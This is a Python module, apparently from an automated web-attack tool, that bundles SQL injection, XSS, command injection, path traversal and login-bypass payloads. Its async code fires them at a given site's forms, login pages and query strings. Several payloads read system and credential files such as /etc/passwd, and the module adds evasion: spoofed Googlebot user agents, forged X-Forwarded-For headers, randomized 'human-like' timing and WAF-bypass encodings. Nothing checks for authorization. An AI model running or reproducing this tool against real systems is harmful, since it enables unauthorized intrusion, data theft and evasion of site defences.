"""
Professional Bypass Techniques Module
Implements sophisticated penetration testing methodologies
Human-like hacker thinking and advanced bypass techniques
"""

import asyncio
import aiohttp
import random
import base64
import hashlib
import urllib.parse
import json
import re
from typing import Dict, List, Any, Tuple
import logging
import time

class ProfessionalBypassEngine:
    """Professional bypass engine implementing advanced penetration testing techniques"""
    
    def __init__(self):
        self.session = None
        self.logger = logging.getLogger(__name__)
        self.bypass_payloads = self._load_bypass_payloads()
        self.evasion_techniques = self._load_evasion_techniques()
        
    def _load_bypass_payloads(self) -> Dict[str, List[str]]:
        """Load comprehensive bypass payloads"""
        return {
            'sql_injection': [
                "' OR '1'='1",
                "' OR 1=1--",
                "' OR 'a'='a",
                "') OR ('1'='1",
                "' UNION SELECT NULL,NULL,NULL--",
                "' AND (SELECT SUBSTRING(@@version,1,1))='5'--",
                "' OR (SELECT COUNT(*) FROM information_schema.tables)>0--",
                "admin'--",
                "admin'/*",
                "' OR 1=1#",
                "' OR 1=1/*",
                "') OR ('1'='1'",
                "' OR '1'='1'--",
                "' OR '1'='1'/*",
                "' OR 1=1 AND ''='",
                "' OR 1=1 AND \"\"=\"",
                "1' ORDER BY 1--+",
                "1' ORDER BY 2--+",
                "1' ORDER BY 3--+",
                "1' UNION SELECT 1,2,3--+",
                "1' UNION ALL SELECT 1,2,3--+"
            ],
            'xss_payloads': [
                "<script>alert('XSS')</script>",
                "<img src=x onerror=alert('XSS')>",
                "<svg onload=alert('XSS')>",
                "javascript:alert('XSS')",
                "<iframe src=javascript:alert('XSS')>",
                "<body onload=alert('XSS')>",
                "<input onfocus=alert('XSS') autofocus>",
                "<select onfocus=alert('XSS') autofocus>",
                "<textarea onfocus=alert('XSS') autofocus>",
                "<keygen onfocus=alert('XSS') autofocus>",
                "<video><source onerror=alert('XSS')>",
                "<audio src=x onerror=alert('XSS')>",
                "<details open ontoggle=alert('XSS')>",
                "<marquee onstart=alert('XSS')>",
                "'><script>alert('XSS')</script>",
                "\"><script>alert('XSS')</script>",
                "<script>alert(String.fromCharCode(88,83,83))</script>",
                "<script>alert(/XSS/)</script>",
                "<script>alert`XSS`</script>",
                "<script>(alert)('XSS')</script>"
            ],
            'command_injection': [
                "; ls",
                "| ls",
                "& ls",
                "&& ls",
                "|| ls",
                "; cat /etc/passwd",
                "| cat /etc/passwd",
                "; whoami",
                "| whoami", 
                "; id",
                "| id",
                "; pwd",
                "| pwd",
                "; uname -a",
                "| uname -a",
                "`ls`",
                "$(ls)",
                "${ls}",
                "; sleep 10",
                "| sleep 10",
                "; ping -c 4 127.0.0.1",
                "| ping -c 4 127.0.0.1"
            ],
            'path_traversal': [
                "../",
                "..\\",
                "..%2f",
                "..%5c",
                "..%252f",
                "..%255c",
                "....//",
                "....\\\\",
                "../../../etc/passwd",
                "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
                "%2e%2e%2f",
                "%2e%2e%5c",
                "..%c0%af",
                "..%c1%9c",
                ".%2e/",
                ".%2e\\",
                "..%u2215",
                "..%u2216"
            ],
            'authentication_bypass': [
                "admin' --",
                "admin'/*",
                "admin' #",
                "admin'//",
                "admin' or '1'='1'--",
                "admin' or 1=1#",
                "admin' or 1=1--",
                "admin') or ('1'='1'--",
                "admin') or 1=1--",
                "admin') or ('1'='1'#",
                "' or 1=1 limit 1 -- -+",
                "admin' /*",
                "admin' or '1'='1",
                "admin' or 'a'='a",
                "admin'or 1=1 or ''='",
                "admin' or 1=1",
                "admin' or 1=1--",
                "admin' or 1=1#",
                "admin'or 1=1#",
                "admin' OR 1=1%00"
            ]
        }
    
    def _load_evasion_techniques(self) -> Dict[str, Any]:
        """Load evasion techniques for WAF/IPS bypass"""
        return {
            'user_agents': [
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15",
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
                "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15",
                "Googlebot/2.1 (+http://www.google.com/bot.html)",
                "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)",
                "Twitterbot/1.0"
            ],
            'encoding_methods': [
                'url_encode',
                'double_url_encode',
                'html_encode',
                'base64_encode',
                'hex_encode',
                'unicode_encode'
            ],
            'request_methods': [
                'GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'HEAD', 'OPTIONS', 'TRACE'
            ],
            'header_manipulation': [
                'X-Forwarded-For',
                'X-Real-IP',
                'X-Originating-IP',
                'X-Remote-IP',
                'X-Client-IP',
                'X-Forwarded-Host',
                'X-Original-URL',
                'X-Rewrite-URL'
            ]
        }
    
    async def comprehensive_bypass_testing(self, target_url: str, forms: List[Dict]) -> Dict[str, Any]:
        """Comprehensive bypass testing using human-like methodologies"""
        
        self.logger.info(f"Starting comprehensive bypass testing for {target_url}")
        
        # Initialize session with evasion techniques
        connector = aiohttp.TCPConnector(ssl=False, limit=20)
        timeout = aiohttp.ClientTimeout(total=30)
        
        self.session = aiohttp.ClientSession(
            connector=connector,
            timeout=timeout
        )
        
        try:
            bypass_results = {
                'authentication_bypasses': [],
                'sql_injection_bypasses': [],
                'xss_bypasses': [],
                'command_injection_bypasses': [],
                'path_traversal_bypasses': [],
                'waf_bypasses': [],
                'session_bypasses': [],
                'authorization_bypasses': []
            }
            
            # Test each form with multiple bypass techniques
            for form in forms:
                form_bypasses = await self._test_form_bypasses(target_url, form)
                
                # Categorize bypasses
                for bypass in form_bypasses:
                    category = bypass.get('category', 'unknown')
                    if category in bypass_results:
                        bypass_results[category].append(bypass)
            
            # Test URL-based bypasses
            url_bypasses = await self._test_url_bypasses(target_url)
            bypass_results['path_traversal_bypasses'].extend(url_bypasses)
            
            # Test authentication bypasses
            auth_bypasses = await self._test_authentication_bypasses(target_url)
            bypass_results['authentication_bypasses'].extend(auth_bypasses)
            
            # Test WAF bypasses
            waf_bypasses = await self._test_waf_bypasses(target_url)
            bypass_results['waf_bypasses'].extend(waf_bypasses)
            
            return bypass_results
            
        finally:
            if self.session:
                await self.session.close()
    
    async def _test_form_bypasses(self, base_url: str, form: Dict) -> List[Dict[str, Any]]:
        """Test form-specific bypass techniques"""
        
        bypasses = []
        form_action = form.get('action', '')
        form_method = form.get('method', 'GET').upper()
        form_inputs = form.get('inputs', [])
        
        # Construct form URL
        if form_action.startswith('http'):
            form_url = form_action
        else:
            form_url = urllib.parse.urljoin(base_url, form_action)
        
        # Test SQL injection bypasses
        if any(input_field.get('type') in ['text', 'password', 'email'] for input_field in form_inputs):
            sql_bypasses = await self._test_sql_injection_bypasses(form_url, form_method, form_inputs)
            bypasses.extend(sql_bypasses)
        
        # Test XSS bypasses
        if any(input_field.get('type') in ['text', 'textarea', 'search'] for input_field in form_inputs):
            xss_bypasses = await self._test_xss_bypasses(form_url, form_method, form_inputs)
            bypasses.extend(xss_bypasses)
        
        # Test command injection bypasses
        if any('file' in input_field.get('name', '').lower() or 'cmd' in input_field.get('name', '').lower() for input_field in form_inputs):
            cmd_bypasses = await self._test_command_injection_bypasses(form_url, form_method, form_inputs)
            bypasses.extend(cmd_bypasses)
        
        return bypasses
    
    async def _test_sql_injection_bypasses(self, form_url: str, method: str, inputs: List[Dict]) -> List[Dict[str, Any]]:
        """Test SQL injection bypass techniques"""
        
        bypasses = []
        
        for payload in self.bypass_payloads['sql_injection'][:10]:  # Limit for performance
            for encoding in ['none', 'url_encode', 'double_url_encode']:
                
                # Encode payload
                encoded_payload = self._encode_payload(payload, encoding)
                
                # Create form data
                form_data = {}
                for input_field in inputs:
                    field_name = input_field.get('name', '')
                    if field_name:
                        if input_field.get('type') in ['text', 'password', 'email']:
                            form_data[field_name] = encoded_payload
                        else:
                            form_data[field_name] = input_field.get('value', '')
                
                # Test with different user agents and headers
                for user_agent in self.evasion_techniques['user_agents'][:3]:
                    
                    headers = {
                        'User-Agent': user_agent,
                        'X-Forwarded-For': '127.0.0.1',
                        'X-Real-IP': '127.0.0.1'
                    }
                    
                    try:
                        await asyncio.sleep(random.uniform(0.5, 1.5))  # Human-like timing
                        
                        if method == 'POST':
                            async with self.session.post(form_url, data=form_data, headers=headers) as response:
                                response_text = await response.text()
                                
                                if self._detect_sql_injection_success(response_text, response.status):
                                    bypasses.append({
                                        'category': 'sql_injection_bypasses',
                                        'payload': payload,
                                        'encoding': encoding,
                                        'user_agent': user_agent,
                                        'form_url': form_url,
                                        'method': method,
                                        'status_code': response.status,
                                        'evidence': self._extract_sql_evidence(response_text),
                                        'severity': 'critical'
                                    })
                        else:
                            # GET method
                            params = urllib.parse.urlencode(form_data)
                            full_url = f"{form_url}?{params}"
                            
                            async with self.session.get(full_url, headers=headers) as response:
                                response_text = await response.text()
                                
                                if self._detect_sql_injection_success(response_text, response.status):
                                    bypasses.append({
                                        'category': 'sql_injection_bypasses',
                                        'payload': payload,
                                        'encoding': encoding,
                                        'user_agent': user_agent,
                                        'form_url': full_url,
                                        'method': method,
                                        'status_code': response.status,
                                        'evidence': self._extract_sql_evidence(response_text),
                                        'severity': 'critical'
                                    })
                    
                    except Exception as e:
                        self.logger.debug(f"Error testing SQL injection: {e}")
                        continue
        
        return bypasses
    
    async def _test_xss_bypasses(self, form_url: str, method: str, inputs: List[Dict]) -> List[Dict[str, Any]]:
        """Test XSS bypass techniques"""
        
        bypasses = []
        
        for payload in self.bypass_payloads['xss_payloads'][:8]:  # Limit for performance
            for encoding in ['none', 'url_encode', 'html_encode']:
                
                # Encode payload
                encoded_payload = self._encode_payload(payload, encoding)
                
                # Create form data
                form_data = {}
                for input_field in inputs:
                    field_name = input_field.get('name', '')
                    if field_name:
                        if input_field.get('type') in ['text', 'textarea', 'search']:
                            form_data[field_name] = encoded_payload
                        else:
                            form_data[field_name] = input_field.get('value', '')
                
                # Test with evasion techniques
                for user_agent in self.evasion_techniques['user_agents'][:2]:
                    
                    headers = {
                        'User-Agent': user_agent,
                        'Referer': form_url
                    }
                    
                    try:
                        await asyncio.sleep(random.uniform(0.3, 1.0))
                        
                        if method == 'POST':
                            async with self.session.post(form_url, data=form_data, headers=headers) as response:
                                response_text = await response.text()
                                
                                if self._detect_xss_success(response_text, payload):
                                    bypasses.append({
                                        'category': 'xss_bypasses',
                                        'payload': payload,
                                        'encoding': encoding,
                                        'user_agent': user_agent,
                                        'form_url': form_url,
                                        'method': method,
                                        'status_code': response.status,
                                        'evidence': self._extract_xss_evidence(response_text, payload),
                                        'severity': 'high'
                                    })
                        else:
                            params = urllib.parse.urlencode(form_data)
                            full_url = f"{form_url}?{params}"
                            
                            async with self.session.get(full_url, headers=headers) as response:
                                response_text = await response.text()
                                
                                if self._detect_xss_success(response_text, payload):
                                    bypasses.append({
                                        'category': 'xss_bypasses',
                                        'payload': payload,
                                        'encoding': encoding,
                                        'user_agent': user_agent,
                                        'form_url': full_url,
                                        'method': method,
                                        'status_code': response.status,
                                        'evidence': self._extract_xss_evidence(response_text, payload),
                                        'severity': 'high'
                                    })
                    
                    except Exception as e:
                        self.logger.debug(f"Error testing XSS: {e}")
                        continue
        
        return bypasses
    
    async def _test_command_injection_bypasses(self, form_url: str, method: str, inputs: List[Dict]) -> List[Dict[str, Any]]:
        """Test command injection bypass techniques"""
        
        bypasses = []
        
        for payload in self.bypass_payloads['command_injection'][:6]:  # Limit for performance
            
            # Create form data
            form_data = {}
            for input_field in inputs:
                field_name = input_field.get('name', '')
                if field_name:
                    if 'file' in field_name.lower() or 'cmd' in field_name.lower():
                        form_data[field_name] = payload
                    else:
                        form_data[field_name] = input_field.get('value', '')
            
            try:
                await asyncio.sleep(random.uniform(0.5, 1.0))
                
                if method == 'POST':
                    async with self.session.post(form_url, data=form_data) as response:
                        response_text = await response.text()
                        
                        if self._detect_command_injection_success(response_text):
                            bypasses.append({
                                'category': 'command_injection_bypasses',
                                'payload': payload,
                                'form_url': form_url,
                                'method': method,
                                'status_code': response.status,
                                'evidence': self._extract_command_evidence(response_text),
                                'severity': 'critical'
                            })
            
            except Exception as e:
                self.logger.debug(f"Error testing command injection: {e}")
                continue
        
        return bypasses
    
    async def _test_url_bypasses(self, base_url: str) -> List[Dict[str, Any]]:
        """Test URL-based path traversal bypasses"""
        
        bypasses = []
        
        for payload in self.bypass_payloads['path_traversal'][:10]:
            
            # Test different URL constructions
            test_urls = [
                f"{base_url}/{payload}etc/passwd",
                f"{base_url}/file.php?file={payload}etc/passwd",
                f"{base_url}/download.php?path={payload}etc/passwd",
                f"{base_url}/view.php?page={payload}etc/passwd"
            ]
            
            for test_url in test_urls:
                try:
                    await asyncio.sleep(random.uniform(0.3, 0.8))
                    
                    async with self.session.get(test_url) as response:
                        response_text = await response.text()
                        
                        if self._detect_path_traversal_success(response_text):
                            bypasses.append({
                                'category': 'path_traversal_bypasses',
                                'payload': payload,
                                'url': test_url,
                                'status_code': response.status,
                                'evidence': self._extract_path_traversal_evidence(response_text),
                                'severity': 'high'
                            })
                
                except Exception as e:
                    self.logger.debug(f"Error testing path traversal: {e}")
                    continue
        
        return bypasses
    
    async def _test_authentication_bypasses(self, base_url: str) -> List[Dict[str, Any]]:
        """Test authentication bypass techniques"""
        
        bypasses = []
        auth_urls = [
            f"{base_url}/login",
            f"{base_url}/admin",
            f"{base_url}/wp-login.php",
            f"{base_url}/administrator"
        ]
        
        for auth_url in auth_urls:
            for payload in self.bypass_payloads['authentication_bypass'][:8]:
                
                auth_data = {
                    'username': payload,
                    'password': 'password',
                    'user': payload,
                    'pass': 'password',
                    'login': payload,
                    'pwd': 'password'
                }
                
                try:
                    await asyncio.sleep(random.uniform(0.5, 1.0))
                    
                    async with self.session.post(auth_url, data=auth_data) as response:
                        response_text = await response.text()
                        
                        if self._detect_auth_bypass_success(response_text, response.status):
                            bypasses.append({
                                'category': 'authentication_bypasses',
                                'payload': payload,
                                'auth_url': auth_url,
                                'status_code': response.status,
                                'evidence': self._extract_auth_evidence(response_text),
                                'severity': 'critical'
                            })
                
                except Exception as e:
                    self.logger.debug(f"Error testing auth bypass: {e}")
                    continue
        
        return bypasses
    
    async def _test_waf_bypasses(self, base_url: str) -> List[Dict[str, Any]]:
        """Test WAF bypass techniques"""
        
        bypasses = []
        
        # Test various WAF bypass techniques
        waf_test_payloads = [
            "<script>alert('XSS')</script>",
            "' OR 1=1--",
            "../../../etc/passwd",
            "; ls -la"
        ]
        
        bypass_techniques = [
            ('case_variation', lambda p: p.swapcase()),
            ('comment_insertion', lambda p: p.replace(' ', '/**/')),
            ('encoding_variation', lambda p: urllib.parse.quote(p)),
            ('double_encoding', lambda p: urllib.parse.quote(urllib.parse.quote(p))),
            ('mixed_case_encoding', lambda p: ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(p)))
        ]
        
        for payload in waf_test_payloads:
            for technique_name, technique_func in bypass_techniques:
                
                try:
                    modified_payload = technique_func(payload)
                    test_url = f"{base_url}/?test={modified_payload}"
                    
                    await asyncio.sleep(random.uniform(0.3, 0.8))
                    
                    async with self.session.get(test_url) as response:
                        response_text = await response.text()
                        
                        # Check if WAF was bypassed (payload executed instead of blocked)
                        if response.status == 200 and not self._detect_waf_block(response_text):
                            bypasses.append({
                                'category': 'waf_bypasses',
                                'original_payload': payload,
                                'modified_payload': modified_payload,
                                'technique': technique_name,
                                'test_url': test_url,
                                'status_code': response.status,
                                'severity': 'medium'
                            })
                
                except Exception as e:
                    self.logger.debug(f"Error testing WAF bypass: {e}")
                    continue
        
        return bypasses
    
    def _encode_payload(self, payload: str, encoding: str) -> str:
        """Encode payload using specified encoding method"""
        
        if encoding == 'url_encode':
            return urllib.parse.quote(payload)
        elif encoding == 'double_url_encode':
            return urllib.parse.quote(urllib.parse.quote(payload))
        elif encoding == 'html_encode':
            return payload.replace('<', '&lt;').replace('>', '&gt;').replace('"', '&quot;').replace("'", '&#x27;')
        elif encoding == 'base64_encode':
            return base64.b64encode(payload.encode()).decode()
        elif encoding == 'hex_encode':
            return ''.join(format(ord(c), 'x') for c in payload)
        else:
            return payload
    
    def _detect_sql_injection_success(self, response_text: str, status_code: int) -> bool:
        """Detect SQL injection success indicators"""
        
        sql_errors = [
            'mysql_fetch_array', 'mysql_num_rows', 'mysqli_query',
            'ORA-01756', 'ORA-00921', 'ORA-00936',
            'Microsoft JET Database', 'ODBC Microsoft Access',
            'PostgreSQL query failed', 'pg_query()',
            'SQLite3::query()', 'sqlite3.OperationalError',
            'syntax error', 'mysql error', 'warning: mysql'
        ]
        
        response_lower = response_text.lower()
        return any(error.lower() in response_lower for error in sql_errors)
    
    def _detect_xss_success(self, response_text: str, payload: str) -> bool:
        """Detect XSS success indicators"""
        
        # Check if payload is reflected without proper encoding
        return payload in response_text or any(
            tag in response_text.lower() for tag in ['<script', '<img', '<svg', '<iframe']
        )
    
    def _detect_command_injection_success(self, response_text: str) -> bool:
        """Detect command injection success indicators"""
        
        command_outputs = [
            'root:', 'bin/bash', 'uid=', 'gid=',
            'total ', 'drwxr-xr-x', 'www-data',
            'apache', 'nginx', 'mysql'
        ]
        
        response_lower = response_text.lower()
        return any(output.lower() in response_lower for output in command_outputs)
    
    def _detect_path_traversal_success(self, response_text: str) -> bool:
        """Detect path traversal success indicators"""
        
        traversal_indicators = [
            'root:x:', 'daemon:', 'bin:', 'sys:',
            'localhost', '127.0.0.1', '[boot loader]'
        ]
        
        response_lower = response_text.lower()
        return any(indicator.lower() in response_lower for indicator in traversal_indicators)
    
    def _detect_auth_bypass_success(self, response_text: str, status_code: int) -> bool:
        """Detect authentication bypass success"""
        
        success_indicators = [
            'dashboard', 'welcome', 'logout', 'admin panel',
            'control panel', 'management', 'profile'
        ]
        
        # Check for redirect to admin/dashboard area
        if status_code in [302, 301]:
            return True
        
        response_lower = response_text.lower()
        return any(indicator.lower() in response_lower for indicator in success_indicators)
    
    def _detect_waf_block(self, response_text: str) -> bool:
        """Detect WAF blocking indicators"""
        
        waf_indicators = [
            'blocked', 'forbidden', 'access denied',
            'security violation', 'request blocked',
            'cloudflare', 'incapsula', 'sucuri'
        ]
        
        response_lower = response_text.lower()
        return any(indicator.lower() in response_lower for indicator in waf_indicators)
    
    def _extract_sql_evidence(self, response_text: str) -> str:
        """Extract SQL injection evidence"""
        
        sql_patterns = [
            r'mysql_.*error.*',
            r'ORA-\d+.*',
            r'Microsoft.*ODBC.*',
            r'PostgreSQL.*error.*',
            r'SQLite.*error.*'
        ]
        
        for pattern in sql_patterns:
            match = re.search(pattern, response_text, re.IGNORECASE)
            if match:
                return match.group(0)
        
        return 'SQL injection detected'
    
    def _extract_xss_evidence(self, response_text: str, payload: str) -> str:
        """Extract XSS evidence"""
        
        if payload in response_text:
            return f"Payload reflected: {payload}"
        
        return 'XSS vulnerability detected'
    
    def _extract_command_evidence(self, response_text: str) -> str:
        """Extract command injection evidence"""
        
        # Look for command output patterns
        lines = response_text.split('\n')
        for line in lines:
            if any(pattern in line.lower() for pattern in ['root:', 'uid=', 'drwx']):
                return line.strip()
        
        return 'Command injection detected'
    
    def _extract_path_traversal_evidence(self, response_text: str) -> str:
        """Extract path traversal evidence"""
        
        lines = response_text.split('\n')
        for line in lines:
            if 'root:x:' in line.lower():
                return line.strip()
        
        return 'Path traversal detected'
    
    def _extract_auth_evidence(self, response_text: str) -> str:
        """Extract authentication bypass evidence"""
        
        if 'dashboard' in response_text.lower():
            return 'Dashboard access gained'
        elif 'admin' in response_text.lower():
            return 'Admin area accessed'
        
        return 'Authentication bypass detected'
